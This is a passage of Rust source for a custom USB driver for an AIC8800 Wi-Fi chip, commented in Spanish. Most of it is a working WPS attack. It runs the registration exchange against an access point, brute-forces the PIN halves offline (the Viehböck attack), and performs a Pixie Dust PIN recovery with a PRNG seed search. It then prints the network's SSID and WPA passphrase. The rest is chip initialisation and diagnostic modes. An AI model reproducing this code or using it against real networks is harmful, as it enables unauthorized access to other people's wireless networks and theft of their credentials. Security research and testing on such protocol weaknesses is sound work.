                rep.inconclusive = Some("EAP failure antes de M3".to_string());
                return rep;
            }
            if code == 3 {
                rep.eap_success = true;
                println!("AIC_WPS_PROBE eap_success");
                continue;
            }
            if code == 1 && etype == 1 {
                rep.identity = true;
                identity_eid = eid;
                identity_at = Some(Instant::now());
                // hostap EAP-WSC: la identidad del enrollee es el literal
                // WFA-SimpleConfig-Enrollee-1-0 (no la MAC); el servidor elige
                // rol enrollee por este string.
                let eap = build_eap_identity_response(eid, WSC_ID_ENROLLEE);
                let frame = build_aic_eap_frame(bssid, sta, &eap);
                let tx_id = send11w(&frame);
                println!("AIC_WPS_PROBE identity_resp enviada ({tx_id})");
                if link.stale {
                    std::thread::spawn(|| unsafe {
                        use windows::core::PCWSTR;
                        use windows::Win32::Devices::DeviceAndDriverInstallation::{
                            CM_Disable_DevNode, CM_Locate_DevNodeW, CM_LOCATE_DEVNODE_FLAGS,
                        };
                        let inst = std::env::var("AIC_WPS_KILL_INST")
                            .unwrap_or_else(|_| "USB\\VID_148F&PID_2573\\6&141493C2&0&3".to_string());
                        let wide: Vec<u16> = inst.encode_utf16().chain(std::iter::once(0)).collect();
                        let mut devinst: u32 = 0;
                        let r1 = CM_Locate_DevNodeW(&mut devinst, PCWSTR(wide.as_ptr()), CM_LOCATE_DEVNODE_FLAGS(0));
                        if r1.0 == 0 {
                            let r = CM_Disable_DevNode(devinst, Default::default());
                            println!("AIC_WPS_PROBE cm_disable_assoc_radio -> {:?}", r);
                        }
                    });
                }
                continue;
            }
            if code != 1 || etype != 0xFE {
                continue;
            }
            // EAP-Expanded: type(1)+vendor(3)+vtype(4)+opcode(1)+flags(1)+payload.
            if f.len() < boff + 9 || boff < 5 {
                continue;
            }
            if f[boff..boff + 3] != [0x00, 0x37, 0x2A] {
                continue;
            }
            let vtype = u32::from_be_bytes([f[boff + 3], f[boff + 4], f[boff + 5], f[boff + 6]]);
            if vtype != 1 {
                continue;
            }
            let opcode = f[boff + 7];
            let eflags = f[boff + 8];
            let eap_len = u16::from_be_bytes([f[boff - 3], f[boff - 2]]) as usize;
            let body_end = (boff - 5 + eap_len).min(f.len());
            if body_end < boff + 9 {
                continue;
            }
            let mut chunk_start = boff + 9;
            let mut total_len: Option<usize> = None;
            if eflags & 0x02 != 0 {
                if chunk_start + 2 > body_end { continue; }
                total_len = Some(u16::from_be_bytes([f[chunk_start], f[chunk_start + 1]]) as usize);
                chunk_start += 2;
            }
            let chunk = &f[chunk_start..body_end];
            let complete: Option<(u8, Vec<u8>)> = if eflags & 0x01 != 0 {
                match frag.as_mut() {
                    Some((fo, fb)) if *fo == opcode => fb.extend_from_slice(chunk),
                    Some(_) => {
                        println!("AIC_WPS_PROBE_FRAG opcode cambia a 0x{opcode:02x}");
                        frag = Some((opcode, chunk.to_vec()));
                    }
                    None => frag = Some((opcode, chunk.to_vec())),
                }
                println!("AIC_WPS_PROBE_FRAG opcode=0x{opcode:02x} flags=0x{eflags:02x} chunk={} total={:?}",
                    chunk.len(), total_len);
                None
            } else if let Some((fo, mut fb)) = frag.take() {
                if fo != opcode {
                    println!("AIC_WPS_PROBE_FRAG opcode final=0x{opcode:02x} esperado=0x{fo:02x}");
                }
                fb.extend_from_slice(chunk);
                Some((opcode, fb))
            } else {
                Some((opcode, chunk.to_vec()))
            };
            let Some((opcode, payload_v)) = complete else { continue; };
            let payload = payload_v.as_slice();
            if opcode == 0x01 {
                // WSC_Start (sin payload): el registrador pide iniciar WSC.
                start_received = true;
                start_eid = eid;
                println!("AIC_WPS_PROBE wsc_start eid={eid} flags=0x{eflags:02x}");
                if rep.m1 && !m1_bytes.is_empty() && last_m1_resend.elapsed() >= Duration::from_secs(1) {
                    last_m1_resend = Instant::now();
                    let eap = build_eap_wfa(2, eid, 0x04, &m1_bytes);
                    let frame = build_aic_eap_frame(bssid, sta, &eap);
                    println!("AIC_WPS_PROBE m1_resend(start) tx={}", send11w(&frame));
                }
                continue;
            }
            if opcode == 0x02 || opcode == 0x05 {
                // Opcodes de control WSC (hostap wps.h): 0x02=WSC_ACK (msg_type
                // 0x0d), 0x05=WSC_Done (msg_type 0x0f). NO son EAP-Success (ese
                // es EAP code=3, tratado arriba). Se validan/loguean sin marcar
                // exito de EAP.
                let ctl_tlvs = wps_parse_tlvs(payload);
                let cmtype = wps_attr_get(&ctl_tlvs, 0x1022).and_then(|v| v.first().copied()).unwrap_or(0);
                let en_ok = wps_attr_get(&ctl_tlvs, 0x101a).map(|v| v == nonce_e.as_slice()).unwrap_or(false);
                let rn_ok = wps_attr_get(&ctl_tlvs, 0x1039).map(|v| v.len() == 16).unwrap_or(false);
                let mt_ok = (opcode == 0x02 && cmtype == MSG_WSC_ACK)
                    || (opcode == 0x05 && cmtype == MSG_WSC_DONE);
                println!("AIC_WPS_PROBE wsc_control opcode=0x{opcode:02x} msg_type=0x{cmtype:02x} flags=0x{eflags:02x} len={} msg_type_ok={} enrollee_nonce_ok={} registrar_nonce_len_ok={}", payload.len(), mt_ok, en_ok, rn_ok);
                continue;
            }
            if opcode != 0x03 && opcode != 0x04 {
                println!("AIC_WPS_PROBE wsc opcode=0x{opcode:02x} ignorado flags=0x{eflags:02x} len={}", payload.len());
                continue;
            }
            let tlvs = wps_parse_tlvs(payload);
            let mtype_dbg = wps_attr_get(&tlvs, 0x1022).and_then(|v| v.first().copied()).unwrap_or(0);
            for (tag, val) in tlvs.iter().take(24) {
                let vpreview = match *tag {
                    0x1022 | 0x104a | 0x1009 | 0x1012 | 0x1002 => format!(" val=0x{}", val.iter().map(|b| format!("{b:02x}")).collect::<String>()),
                    _ => String::new(),
                };
                println!("  [wps] opcode=0x{opcode:02x} msg=0x{mtype_dbg:02x} attr=0x{tag:04x} len={}{}", val.len(), vpreview);
            }
            if opcode == 0x03 {
                let c = wps_attr_get(&tlvs, 0x1009)
                    .filter(|e| e.len() >= 2)
                    .map(|e| u16::from_be_bytes([e[0], e[1]]));
                if let Some(c) = c {
                    rep.cfg_error = Some(c);
                }
                println!("AIC_WPS_PROBE nack opcode=0x03 cfg_error={:?}", rep.cfg_error);
                match rep.cfg_error {
                    Some(c) if c == CFG_SETUP_LOCKED => rep.locked = Some(c),
                    Some(CFG_DEV_PWD_AUTH_FAILURE) => {
                        if rep.m5 {
                            rep.second_half_rejected = Some(CFG_DEV_PWD_AUTH_FAILURE);
                        } else {
                            rep.first_half_rejected = Some(CFG_DEV_PWD_AUTH_FAILURE);
                        }
                    }
                    Some(c) => rep.inconclusive = Some(format!("NACK config_error={c}")),
                    None => rep.inconclusive = Some("NACK sin ConfigError".to_string()),
                }
                return rep;
            }
            let mtype = wps_attr_get(&tlvs, 0x1022).and_then(|v| v.first().copied()).unwrap_or(0);
            if mtype == MSG_M2D {
                // M2D = el registrador no tiene Device Password para este
                // enrollee. NO prueba el PIN ni termina la sesion: hostap
                // contesta WSC_ACK (con los nonces del M2D) y vuelve a esperar
                // M2/M2D (wps_enrollee_get_msg case RECEIVED_M2D).
                match parse_m2d(payload) {
                    Ok(info) => {
                        if info.enrollee_nonce != nonce_e {
                            rep.inconclusive = Some("M2D con enrollee nonce ajeno".to_string());
                            println!("AIC_WPS_PROBE m2d_error=enrollee_nonce_mismatch");
                            return rep;
                        }
                        rep.m2d = true;
                        rep.inconclusive = Some(format!(
                            "M2D del AP (cfg_error={}): registrador WPS sin sesion activa; WSC_ACK enviado; sin M2 (se detiene sin reintentar)",
                            info.config_error
                        ));
                        let ack = wps_build_wsc_ack(&info.enrollee_nonce, &info.registrar_nonce);
                        let eap_ack = build_eap_wfa(2, eid, 0x02, &ack);
                        let frame_ack = build_aic_eap_frame(bssid, sta, &eap_ack);
                        let tx_ack = send11w(&frame_ack);
                        println!(
                            "AIC_WPS_PROBE m2d cfg_error={} enrollee_nonce_ok=true wsc_ack_sent len={} tx={}",
                            info.config_error, ack.len(), tx_ack
                        );
                        // M2D = registrador sin Device Password/sesión activa
                        // (hostap: WSC_ACK y esperar M2). No hay M2 que esperar
                        // en Auto: se devuelve el intento ya para no gastar
                        // timeout ni reintentos.
                        return rep;
                    }
                    Err(e) => {
                        rep.inconclusive = Some(format!("M2D invalido: {e}"));
                        println!("AIC_WPS_PROBE m2d_error={e}");
                        return rep;
                    }
                }
            }
            if mtype == MSG_M2 {
                rep.m2 = true;
                let m2_payload = payload.to_vec();
                rep.pubr_len = wps_attr_get(&tlvs, 0x1032).map(|v| v.len()).unwrap_or(0);
                let rnonce_ok = wps_attr_get(&tlvs, 0x1039).map(|v| v.len()) == Some(16);
                println!("AIC_WPS_PROBE m2 pubr_len={} rnonce={}", rep.pubr_len, if rnonce_ok { "presente" } else { "AUSENTE" });
                match wps_session.process_m2(&m2_payload, &m1_bytes, pin) {
                    Ok(()) => {
                        let mut es1 = [0u8; 16];
                        let mut es2 = [0u8; 16];
                        rng.fill_bytes(&mut es1);
                        rng.fill_bytes(&mut es2);
                        match wps_session.build_m3(&m2_payload, es1, es2) {
                            Ok(m3) => {
                                m3_bytes = m3.clone();
                                let eap = build_eap_wfa(2, eid, 0x04, &m3);
                                let frame = build_aic_eap_frame(bssid, sta, &eap);
                                let _ = send11(&frame);
                                rep.m3 = true;
                                println!("AIC_WPS_PROBE m3_sent len={} pin={}", m3.len(), wps_mask(pin));
                            }
                            Err(e) => println!("AIC_WPS_PROBE m3_error={e}"),
                        }
                    }
                    Err(e) => println!("AIC_WPS_PROBE m2_error={e}"),
                }
            } else if mtype == MSG_M4 {
                rep.m4 = true;
                match wps_session.process_m4(payload, &m3_bytes) {
                    Ok(()) => {
                        rep.cfg_error = Some(0);
                        println!("AIC_WPS_PROBE m4 cfg_error=Some(0) primera_mitad_probada");
                        let mut iv5 = [0u8; 16];
                        rng.fill_bytes(&mut iv5);
                        match wps_session.build_m5(payload, &iv5) {
                            Ok(m5) => {
                                m5_bytes = m5.clone();
                                let eap = build_eap_wfa(2, eid, 0x04, &m5);
                                let frame = build_aic_eap_frame(bssid, sta, &eap);
                                let _ = send11(&frame);
                                rep.m5 = true;
                                println!("AIC_WPS_PROBE m5_sent len={}", m5.len());
                            }
                            Err(e) => {
                                rep.inconclusive = Some(format!("m5: {e}"));
                                println!("AIC_WPS_PROBE m5_error={e}");
                                break;
                            }
                        }
                    }
                    Err(WpsError::FirstHalfRejected(c)) => {
                        rep.cfg_error = Some(c);
                        println!("AIC_WPS_PROBE m4 cfg_error=Some({c})");
                        if c == CFG_SETUP_LOCKED {
                            rep.locked = Some(c);
                        } else {
                            rep.first_half_rejected = Some(c);
                        }
                        break;
                    }
                    Err(WpsError::Config(c)) => {
                        rep.cfg_error = Some(c);
                        if c == CFG_SETUP_LOCKED {
                            rep.locked = Some(c);
                        } else if c == CFG_DEV_PWD_AUTH_FAILURE {
                            rep.first_half_rejected = Some(c);
                        } else {
                            rep.inconclusive = Some(format!("m4 config_error={c}"));
                        }
                        break;
                    }
                    Err(WpsError::FirstHalfMismatch) => {
                        // Ataque offline (Viehböck): quien conoce el PIN es el
                        // AP; R-Hash1 permite probar 10.000 mitades sin
                        // volver a hablarle. Si sale, seguimos con M5.
                        println!("AIC_WPS_PROBE m4 primera_mitad_no_coincide; recuperando offline");
                        match wps_session.brute_first_half(payload, &m3_bytes) {
                            Ok(p1) => {
                                println!("AIC_WPS_PROBE m4 p1_recuperada={p1:04} (offline)");
                                let mut iv5 = [0u8; 16];
                                rng.fill_bytes(&mut iv5);
                                match wps_session.build_m5(payload, &iv5) {
                                    Ok(m5) => {
                                        m5_bytes = m5.clone();
                                        let eap = build_eap_wfa(2, eid, 0x04, &m5);
                                        let frame = build_aic_eap_frame(bssid, sta, &eap);
                                        let _ = send11(&frame);
                                        rep.m5 = true;
                                        println!("AIC_WPS_PROBE m5_sent len={}", m5.len());
                                    }
                                    Err(e) => {
                                        rep.inconclusive = Some(format!("m5: {e}"));
                                        println!("AIC_WPS_PROBE m5_error={e}");
                                        break;
                                    }
                                }
                            }
                            Err(e) => {
                                rep.cfg_error = Some(CFG_DEV_PWD_AUTH_FAILURE);
                                rep.first_half_rejected = Some(CFG_DEV_PWD_AUTH_FAILURE);
                                println!("AIC_WPS_PROBE m4 sin recuperacion offline: {e}");
                                break;
                            }
                        }
                    }
                    Err(e) => {
                        rep.inconclusive = Some(format!("m4: {e}"));
                        println!("AIC_WPS_PROBE m4_error={e}");
                        break;
                    }
                }
            } else if mtype == MSG_M6 {
                rep.m6 = true;
                match wps_session.process_m6(payload, &m5_bytes) {
                    Ok(()) => {
                        println!("AIC_WPS_PROBE m6 ok segunda_mitad_en_curso");
                        let mut iv7 = [0u8; 16];
                        rng.fill_bytes(&mut iv7);
                        match wps_session.build_m7(payload, &iv7) {
                            Ok(m7) => {
                                m7_bytes = m7.clone();
                                let eap = build_eap_wfa(2, eid, 0x04, &m7);
                                let frame = build_aic_eap_frame(bssid, sta, &eap);
                                let _ = send11(&frame);
                                rep.m7 = true;
                                println!("AIC_WPS_PROBE m7_sent len={}", m7.len());
                            }
                            Err(e) => {
                                rep.inconclusive = Some(format!("m7: {e}"));
                                println!("AIC_WPS_PROBE m7_error={e}");
                                break;
                            }
                        }
                    }
                    Err(WpsError::SecondHalfMismatch) => {
                        // Igual que en M4: recuperar P2 offline desde R-Hash2.
                        println!("AIC_WPS_PROBE m6 segunda_mitad_no_coincide; recuperando offline");
                        match wps_session.brute_second_half(payload, &m5_bytes) {
                            Ok(p2) => {
                                println!("AIC_WPS_PROBE m6 p2_recuperada={} (offline)", String::from_utf8_lossy(&p2));
                                let mut iv7 = [0u8; 16];
                                rng.fill_bytes(&mut iv7);
                                match wps_session.build_m7(payload, &iv7) {
                                    Ok(m7) => {
                                        m7_bytes = m7.clone();
                                        let eap = build_eap_wfa(2, eid, 0x04, &m7);
                                        let frame = build_aic_eap_frame(bssid, sta, &eap);
                                        let _ = send11(&frame);
                                        rep.m7 = true;
                                        println!("AIC_WPS_PROBE m7_sent len={}", m7.len());
                                    }
                                    Err(e) => {
                                        rep.inconclusive = Some(format!("m7: {e}"));
                                        println!("AIC_WPS_PROBE m7_error={e}");
                                        break;
                                    }
                                }
                            }
                            Err(e) => {
                                rep.cfg_error = Some(CFG_DEV_PWD_AUTH_FAILURE);
                                rep.second_half_rejected = Some(CFG_DEV_PWD_AUTH_FAILURE);
                                println!("AIC_WPS_PROBE m6 sin recuperacion offline: {e}");
                                break;
                            }
                        }
                    }
                    Err(WpsError::Config(c)) => {
                        rep.cfg_error = Some(c);
                        println!("AIC_WPS_PROBE m6 cfg_error=Some({c})");
                        if c == CFG_SETUP_LOCKED {
                            rep.locked = Some(c);
                        } else if c == CFG_DEV_PWD_AUTH_FAILURE {
                            rep.second_half_rejected = Some(c);
                        } else {
                            rep.inconclusive = Some(format!("m6 config_error={c}"));
                        }
                        break;
                    }
                    Err(e) => {
                        rep.inconclusive = Some(format!("m6: {e}"));
                        println!("AIC_WPS_PROBE m6_error={e}");
                        break;
                    }
                }
            } else if mtype == MSG_M8 {
                rep.m8 = true;
                match wps_session.process_m8(payload, &m7_bytes) {
                    Ok(cred) => {
                        println!(
                            "AIC_WPS_CREDENTIAL ssid={:?} psk={:?} psk_hex={} auth={} encr={}",
                            cred.ssid,
                            String::from_utf8_lossy(&cred.psk),
                            hex_str(&cred.psk),
                            cred.auth_type,
                            cred.encr_type
                        );
                        println!(
                            "AIC_WPS_CRED ssid_hex={} psk_hex={} auth={} encr={}",
                            hex_str(cred.ssid.as_bytes()),
                            hex_str(&cred.psk),
                            cred.auth_type,
                            cred.encr_type
                        );
                        rep.cred = Some(cred);
                        // Tras M8 el enrollee envia WSC_Done (opcode 0x05,
                        // msg_type 0x0f) para cerrar la negociacion WPS.
                        let wsc_done = wps_build_wsc_done(&nonce_e, &wps_session.nonce_r);
                        let eap_done = build_eap_wfa(2, eid, 0x05, &wsc_done);
                        let frame_done = build_aic_eap_frame(bssid, sta, &eap_done);
                        let tx_done = send11w(&frame_done);
                        println!("AIC_WPS_PROBE wsc_done_sent len={} tx={}", wsc_done.len(), tx_done);
                        break;
                    }
                    Err(WpsError::Config(c)) => {
                        rep.cfg_error = Some(c);
                        println!("AIC_WPS_PROBE m8 cfg_error=Some({c})");
                        if c == CFG_SETUP_LOCKED {
                            rep.locked = Some(c);
                        } else {
                            rep.inconclusive = Some(format!("m8 config_error={c}"));
                        }
                        break;
                    }
                    Err(e) => {
                        rep.inconclusive = Some(format!("m8: {e}"));
                        println!("AIC_WPS_PROBE m8_error={e}");
                        break;
                    }
                }
            }
        }
    }
    rep
}

// ── WPS registrar live (E0-46 F6): el AIC actua como registrador y captura
// M1/M3/M5/M7 del objetivo enrollee para Pixie. Requiere el PIN para
// R-Hash1/2 en M4/M6 (ruta known-PIN/test); la ruta PIN desconocido queda
// para captura pasiva + AuthKey del mismo intercambio, sin simulacion.

#[allow(unused_assignments)] // los payloads M3/M5 se inicializan antes del primer uso real
fn wps_registrar_attempt(
    h: &DeviceHandle<Context>,
    link: &WpsLink,
    pin: &[u8; 8],
    timeout: Duration,
) -> WpsAttemptReport {
    use rand::RngCore;
    let mut rng = rand::thread_rng();
    let mut db = vec![0u8; RX_URB_BUF];
    let bssid = link.bssid;
    let sta = link.sta;
    let send11w = |f: &[u8]| wps_send_data(h, link.vif, f, true, link.freq);
    let mut rep = WpsAttemptReport::default();
    rep.pin = Some(*pin);
    if wps_cancel_requested() {
        rep.cancelled = true;
        return rep;
    }
    // Pixie por semilla (Fase 1/2): si el llamador habilita `AIC_WPS_PIXIE_SEEDS`,
    // tras M3 se busca la semilla del PRNG del AP y se recupera el PIN real,
    // que sustituye al placeholder para que M4/M6 sean válidos.
    let pixie_seed_count: u64 = std::env::var("AIC_WPS_PIXIE_SEEDS")
        .ok()
        .and_then(|v| v.trim().parse().ok())
        .unwrap_or(0);
    let pixie_model = match std::env::var("AIC_WPS_PIXIE_MODEL").ok().as_deref() {
        Some("mt") | Some("mt19937") => PixiePrng::Mt19937,
        _ => PixiePrng::Sha256Ctr,
    };
    let pixie_seed_start: u64 = std::env::var("AIC_WPS_PIXIE_SEED_START")
        .ok()
        .and_then(|v| v.trim().parse().ok())
        .unwrap_or_else(|| {
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .map(|d| d.as_secs())
                .unwrap_or(0)
                .saturating_sub(3600)
        });
    let uuid_r = {
        use sha2::{Digest, Sha256};
        let mut hasher = Sha256::new();
        hasher.update(sta);
        hasher.update(b"wpsreg");
        let out = hasher.finalize();
        let mut u = [0u8; 16];
        u.copy_from_slice(&out[..16]);
        u
    };
    let nonce_r = {
        let mut n = [0u8; 16];
        rng.fill_bytes(&mut n);
        n
    };
    let mut session = RegistrarSession::new(sta, uuid_r, nonce_r, link.privk.clone(), pin);
    let mut eid: u8 = 1;
    let send_frame = |code: u8, id: u8, opcode: u8, payload: &[u8]| -> String {
        let eap = build_eap_wfa(code, id, opcode, payload);
        let frame = build_aic_eap_frame(bssid, sta, &eap);
        send11w(&frame)
    };
    println!("AIC_WPS_REG start wsc_start id={eid} pin={}", wps_mask(pin));
    let _ = send_frame(1, eid, 0x01, &[]);
    eid = eid.wrapping_add(1);
    let deadline = Instant::now() + timeout;
    let mut m1_payload = Vec::new();
    let mut m2_payload = Vec::new();
    let mut m3_payload: Option<Vec<u8>> = None;
    let mut m4_payload = Vec::new();
    let mut m5_payload: Option<Vec<u8>> = None;
    let mut m6_payload = Vec::new();
    let mut frag: Option<(u8, Vec<u8>)> = None;
    let mut last_wsc = Instant::now();
    let mut rs1 = [0u8; 16];
    let mut rs2 = [0u8; 16];
    let mut iv4 = [0u8; 16];
    let mut iv6 = [0u8; 16];
    rng.fill_bytes(&mut rs1);
    rng.fill_bytes(&mut rs2);
    rng.fill_bytes(&mut iv4);
    rng.fill_bytes(&mut iv6);
    while Instant::now() < deadline {
        if wps_cancel_requested() {
            rep.cancelled = true;
            break;
        }
        if m1_payload.is_empty() && last_wsc.elapsed() >= Duration::from_secs(2) {
            last_wsc = Instant::now();
            let _ = send_frame(1, eid, 0x01, &[]);
            eid = eid.wrapping_add(1);
        }
        let n = match h.read_bulk(ep_in(), &mut db, Duration::from_millis(200)) {
            Ok(n) => n,
            Err(_) => continue,
        };
        for (rf, f) in rx_frames(&db, n) {
            let ft = (rf.fc >> 2) & 3;
            let st = (rf.fc >> 4) & 0xf;
            if ft == 0 && st == 1 && rf.a1 == sta && f.len() >= 28 {
                continue;
            }
            if ft != 2 {
                continue;
            }
            if rf.a2 != bssid {
                continue;
            }
            let Some((_code, _eid_rx, etype, boff)) = parse_eapol_eap(f, rf.fc) else {
                continue;
            };
            if etype != 0xFE {
                continue;
            }
            if f.len() < boff + 9 || boff < 5 {
                continue;
            }
            if f[boff..boff + 3] != [0x00, 0x37, 0x2A] {
                continue;
            }
            let vtype = u32::from_be_bytes([f[boff + 3], f[boff + 4], f[boff + 5], f[boff + 6]]);
            if vtype != 1 {
                continue;
            }
            let opcode = f[boff + 7];
            let eflags = f[boff + 8];
            let eap_len = u16::from_be_bytes([f[boff - 3], f[boff - 2]]) as usize;
            let body_end = (boff - 5 + eap_len).min(f.len());
            if body_end < boff + 9 {
                continue;
            }
            let chunk_start = boff + 9;
            let chunk = &f[chunk_start..body_end];
            let complete: Option<(u8, Vec<u8>)> = if eflags & 0x01 != 0 {
                match frag.as_mut() {
                    Some((fo, fb)) if *fo == opcode => fb.extend_from_slice(chunk),
                    Some(_) => frag = Some((opcode, chunk.to_vec())),
                    None => frag = Some((opcode, chunk.to_vec())),
                }
                None
            } else if let Some((fo, mut fb)) = frag.take() {
                if fo != opcode {
                    println!("AIC_WPS_REG_FRAG opcode cambia a 0x{opcode:02x} esperado=0x{fo:02x}");
                }
                fb.extend_from_slice(chunk);
                Some((opcode, fb))
            } else {
                Some((opcode, chunk.to_vec()))
            };
            let Some((opcode, payload_v)) = complete else { continue; };
            let payload = payload_v.as_slice();
            if opcode != 0x04 && opcode != 0x01 {
                continue;
            }
            if opcode == 0x01 {
                // WSC_Start del AP (enrollee): el registrador ya inicio; ignorar.
                continue;
            }
            let tlvs = wps_parse_tlvs(payload);
            let mtype = wps_attr_get(&tlvs, 0x1022)
                .and_then(|v| v.first().copied())
                .unwrap_or(0);
            match mtype {
                MSG_M1 if !rep.m1 => {
                    rep.m1 = true;
                    m1_payload = payload.to_vec();
                    if let Err(e) = session.process_m1(payload) {
                        rep.inconclusive = Some(format!("m1: {e}"));
                        return rep;
                    }
                    match session.build_m2(&m1_payload) {
                        Ok(m2) => {
                            m2_payload = m2.clone();
                            let _ = send_frame(1, eid, 0x03, &m2);
                            println!("AIC_WPS_REG m2_tx id={eid}");
                            eid = eid.wrapping_add(1);
                            rep.m2 = true;
                        }
                        Err(e) => {
                            rep.inconclusive = Some(format!("m2: {e}"));
                            return rep;
                        }
                    }
                }
                MSG_M3 if !rep.m3 => {
                    rep.m3 = true;
                    m3_payload = Some(payload.to_vec());
                    if let Err(e) = session.process_m3(m3_payload.as_deref().unwrap_or(&[]), &m2_payload) {
                        rep.inconclusive = Some(format!("m3: {e}"));
                        return rep;
                    }
                    // Pixie por semilla: con M1+M3 se intenta recuperar el PIN
                    // antes de enviar M4 (así M4/M6 salen correctos a la primera).
                    // Por trozos para respetar Detener y dar progreso.
                    if pixie_seed_count > 0 {
                        let mut start = pixie_seed_start;
                        let mut left = pixie_seed_count;
                        let mut hit = None;
                        // Respeta Detener Y el deadline del intento: la
                        // búsqueda no debe comerse el intercambio WPS.
                        while left > 0 && !wps_cancel_requested() && Instant::now() < deadline {
                            let chunk = left.min(500);
                            hit = session.pixie_recover_pin_from_seeds(start, chunk, pixie_model);
                            if hit.is_some() {
                                break;
                            }
                            start = start.saturating_add(chunk);
                            left -= chunk;
                            println!("AIC_WPS_REG pixie_progress desde={start} quedan={left}");
                        }
                        if wps_cancel_requested() {
                            rep.cancelled = true;
                            return rep;
                        }
                        if hit.is_none() && left > 0 {
                            println!("AIC_WPS_REG pixie_budget agotado (deadline) quedan={left}");
                        }
                        match hit {
                            Some(hit) => {
                                rep.pixie_ok = true;
                                rep.pin = Some(hit.pin);
                                session.set_pin(hit.pin);
                                println!(
                                    "AIC_WPS_REG pixie_seed={} modelo={:?} pixie_pin={}",
                                    hit.seed, pixie_model, wps_mask(&hit.pin)
                                );
                            }
                            None => println!(
                                "AIC_WPS_REG pixie_seeds={} rango={}..{} sin coincidencia",
                                pixie_seed_count,
                                pixie_seed_start,
                                pixie_seed_start.saturating_add(pixie_seed_count)
                            ),
                        }
                    }
                    match session.build_m4(m3_payload.as_deref().unwrap_or(&[]), rs1, rs2, &iv4) {
                        Ok(m4) => {
                            m4_payload = m4.clone();
                            let _ = send_frame(1, eid, 0x03, &m4);
                            println!("AIC_WPS_REG m4_tx id={eid}");
                            eid = eid.wrapping_add(1);
                            rep.m4 = true;
                        }
                        Err(e) => {
                            rep.inconclusive = Some(format!("m4: {e}"));
                            return rep;
                        }
                    }
                }
                MSG_M5 if !rep.m5 => {
                    rep.m5 = true;
                    m5_payload = Some(payload.to_vec());
                    if let Err(e) = session.process_m5(m5_payload.as_deref().unwrap_or(&[]), &m4_payload) {
                        rep.inconclusive = Some(format!("m5: {e}"));
                        return rep;
                    }
                    match session.build_m6(m5_payload.as_deref().unwrap_or(&[]), rs2, &iv6) {
                        Ok(m6) => {
                            m6_payload = m6.clone();
                            let _ = send_frame(1, eid, 0x03, &m6);
                            println!("AIC_WPS_REG m6_tx id={eid}");
                            eid = eid.wrapping_add(1);
                            rep.m6 = true;
                        }
                        Err(e) => {
                            rep.inconclusive = Some(format!("m6: {e}"));
                            return rep;
                        }
                    }
                }
                MSG_M7 if !rep.m7 => {
                    rep.m7 = true;
                    if let Err(e) = session.process_m7(payload, &m6_payload) {
                        rep.inconclusive = Some(format!("m7: {e}"));
                        return rep;
                    }
                    println!("AIC_WPS_REG m7_ok");
                }
                _ => {}
            }
        }
        if rep.m7 {
            break;
        }
    }
    if rep.m7 {
        let (pke, pkr, h1, h2, auth, es1, es2) = session.pixie_inputs();
        match pixie_recover_pin(&auth, &pke, &pkr, &h1, &h2, &es1, &es2) {
            Some(pin) => {
                rep.pin = Some(pin);
                rep.pixie_ok = true;
                println!("AIC_WPS_REG pixie_pin={}", wps_mask(&pin));
            }
            None => rep.inconclusive = Some("pixie no match".into()),
        }
    } else if rep.inconclusive.is_none() {
        rep.inconclusive = Some("sin M7".into());
    }
    rep
}

fn main() {
    let ctx = Context::new().unwrap();
    let mut handle = None;
    let mut found_pid: u16 = 0;
    for dev in ctx.devices().unwrap().iter() {
        if let Ok(d) = dev.device_descriptor() {
            if d.vendor_id() == VID && (d.product_id() == PID_ROM || d.product_id() == PID_FW) {
                found_pid = d.product_id();
                handle = Some(dev.open().unwrap());
                break;
            }
        }
    }
    let h = match handle { Some(h) => h, None => { println!("AIC8800 not found (ni 8D80 ROM ni 8D83 FW)"); std::process::exit(3); } };
    h.set_auto_detach_kernel_driver(true).ok();
    // OJO: set_active_configuration(1) resetea el chip y con WinUSB invalida el
    // handle (write ERR: NotFound). Solo lo forzamos si no hay config activa.
    match h.active_configuration() {
        Ok(c) => println!("active_configuration = {c} (no se toca)"),
        Err(e) => {
            println!("active_configuration ERR {e:?} -> intentando set 1");
            let _ = h.set_active_configuration(1);
        }
    }
    println!("claim_interface(0) -> {:?}", h.claim_interface(0));
    set_endpoints_from_descriptor(&h);
    if std::env::var("AIC_NOHALT").is_ok() {
        println!("(AIC_NOHALT: sin clear_halt, el pipe se deja como lo dejo el driver anterior)");
    } else {
        let _ = h.clear_halt(ep_out());
        let _ = h.clear_halt(ep_in());
    }
    let modo = if found_pid == PID_ROM { "ROM/bootloader (bulk OK)" } else { "firmware en RAM (IPC)" };
    println!("AIC8800 open; PID={found_pid:#06x} {modo}; EP_OUT={:#04x} EP_IN={:#04x}", ep_out(), ep_in());

    let mut buf = [0u8; 1024];

    // Modo listen: sonda el ROM desde el instante 0 (sin esperas) y sin tocar
    // el pipe (AIC_NOHALT=1), para ver si hay ventana de tiempo o si el
    // clear_halt deja el endpoint muerto.
    if std::env::args().nth(1).as_deref() == Some("listen") {
        let msg = build_msg(DBG_MEM_READ_REQ, TASK_DBG, DRV_TASK_ID, &0x4050_0000u32.to_le_bytes());
        let max_ms: u64 = std::env::args().nth(2).and_then(|s| s.parse().ok()).unwrap_or(15000);
        let t0 = Instant::now();
        println!("  sonda desde t=0 (EP {:#04x}), ventana {max_ms} ms", ep_out());
        loop {
            let el = t0.elapsed().as_millis() as u64;
            match h.write_bulk(ep_out(), &msg, Duration::from_millis(180)) {
                Ok(n) => {
                    println!("  t={el} ms: WRITE OK ({n} B) -> el ROM acepta en esta ventana");
                    let mut rb = [0u8; 1024];
                    match read_m(&h, &mut rb, Duration::from_millis(1500)) {
                        Some((id, p)) => println!("  CFM id={id} {:?}", &p[..p.len().min(24)]),
                        None => println!("  sin CFM"),
                    }
                    if let Ok(fw) = std::env::var("AIC_FMACFW") {
                        println!("  encadenando rom_boot con {fw}");
                        rom_boot(&h, &fw, FW_FMAC_BASE);
                    }
                    break;
                }
                Err(e) => {
                    if el % 1000 < 200 { println!("  t={el} ms: {e:?}"); }
                }
            }
            if el > max_ms { println!("  fin de ventana sin ACK"); break; }
            std::thread::sleep(Duration::from_millis(60));
        }
        return;
    }

    // Modo wtest: probar variantes de disparo del bulk en ROM (diagnostico).
    if std::env::args().nth(1).as_deref() == Some("wtest") {
        let msg = build_msg(DBG_MEM_READ_REQ, TASK_DBG, DRV_TASK_ID, &0x4050_0000u32.to_le_bytes());
        println!("msg de {} bytes: {}", msg.len(), hex_str(&msg));
        let tryw = |label: &str, ep: u8, data: &[u8], ms: u64| {
            match h.write_bulk(ep, data, Duration::from_millis(ms)) {
